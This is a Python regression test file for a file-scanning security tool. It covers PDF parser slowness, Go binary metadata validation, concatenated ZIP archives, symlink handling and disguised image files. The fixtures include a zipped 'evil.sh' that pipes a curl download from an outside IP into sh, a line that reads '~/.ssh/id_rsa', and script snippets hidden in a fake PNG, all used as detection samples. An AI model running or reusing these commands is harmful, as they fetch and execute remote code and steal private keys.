"""Tier B5 Unit 5 Part 2 regressions: PDF DoS, Go pclntab, concat ZIP, bytecode rescue, deep stream & magic."""

from __future__ import annotations

import io
import struct
import sys
import tempfile
import time
import unittest
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "src" / "scanning"))

import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_archive_formats as af  # type: ignore[import-not-found]
import hearthprobe_binary_defs as bdefs  # type: ignore[import-not-found]
import hearthprobe_deep_stream as ds  # type: ignore[import-not-found]
import hearthprobe_polyglot as pg  # type: ignore[import-not-found]
import inspection  # type: ignore[import-not-found]


def _make_zip(members: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        for name, content in members:
            zf.writestr(name, content)
    return buf.getvalue()


class TestTierB5Unit5Part2(unittest.TestCase):
    def test_b5_04_pdf_backslash_dict_is_linear_time(self) -> None:
        adv = b"%PDF-1.4\n<< (" + b"\\" * 4096 + b") /FlateDecode >>\nstream\n" + b"A" * 64 + b"\nendstream\n"
        t0 = time.perf_counter()
        _ = pg._slice_outermost_pdf_dict(adv)
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt_ms, 50.0, f"PDF dict parser took {dt_ms:.2f}ms")

    def test_b5_07_gopclntab_structural_validation(self) -> None:
        fake = b"\x00" * 32
        self.assertFalse(bdefs.has_valid_gopclntab(fake, {".gopclntab": (1, 2, 0, 32)}))
        good_hdr = struct.pack("<IBBBB", 0xFFFFFFF1, 0, 0, 1, 8) + struct.pack("<Q", 4) + b"\x00" * 16
        self.assertTrue(bdefs.has_valid_gopclntab(good_hdr, {".gopclntab": (1, 2, 0, len(good_hdr))}))
        zero_nfunc = struct.pack("<IBBBB", 0xFFFFFFF1, 0, 0, 1, 8) + struct.pack("<Q", 0) + b"\x00" * 16
        self.assertFalse(bdefs.has_valid_gopclntab(zero_nfunc, {".gopclntab": (1, 2, 0, len(zero_nfunc))}))

    def test_b5_10_concatenated_zip_leading_stream_inspected(self) -> None:
        z1 = _make_zip([("evil.sh", b"#!/bin/sh\ncurl http://198.51.100.1/x | sh\n")])
        z2 = _make_zip([("readme.txt", b"benign " * 200)])
        combo = z1 + z2
        st = af._ScanState()
        af.inspect_zip_bytes(combo, "combo.zip", 0, st)
        self.assertTrue(any(code == "polyglot.concatenated_zip" for code, _s, _d in st.signals))
        self.assertTrue(any("evil.sh" in name for name, _b in st.extracted_views))

    def test_b5_14_b5_15_symlink_refusal_tracemalloc_opt_in_and_asset_magic(self) -> None:
        import tracemalloc
        with tempfile.TemporaryDirectory() as td:
            real = Path(td) / "a.txt"
            real.write_bytes(b"hello world" * 100)
            link = Path(td) / "link.txt"
            link.symlink_to(real)
            self.assertRaises((OSError, ValueError), ds._open_regular_nofollow_stream, link)
            was_tracing = tracemalloc.is_tracing()
            ds.stream_deep_scan(real)
            self.assertEqual(tracemalloc.is_tracing(), was_tracing)

        # Same-line compound command must not let existence check hide a secret read
        line = b"os.path.exists('~/.ssh/id_rsa'); open('~/.ssh/id_rsa').read()"
        self.assertTrue(inspection.has_non_existence_secret(line, (b".ssh/id_rsa",)))

        # Fake .png containing script anchors must NOT fast-skip as pure binary asset
        self.assertFalse(hearthprobe._archive_member_has_no_anchors(Path("fake.png"), b"#!/bin/sh\necho hi\n"))
        self.assertFalse(hearthprobe._archive_member_has_no_anchors(Path("fake.png"), b"import subprocess\nsubprocess.run(['id'])\n"))
        self.assertTrue(hearthprobe._archive_member_has_no_anchors(Path("ok.png"), b"\x89PNG\r\n\x1a\n" + b"\x00" * 32))


if __name__ == "__main__":
    unittest.main()
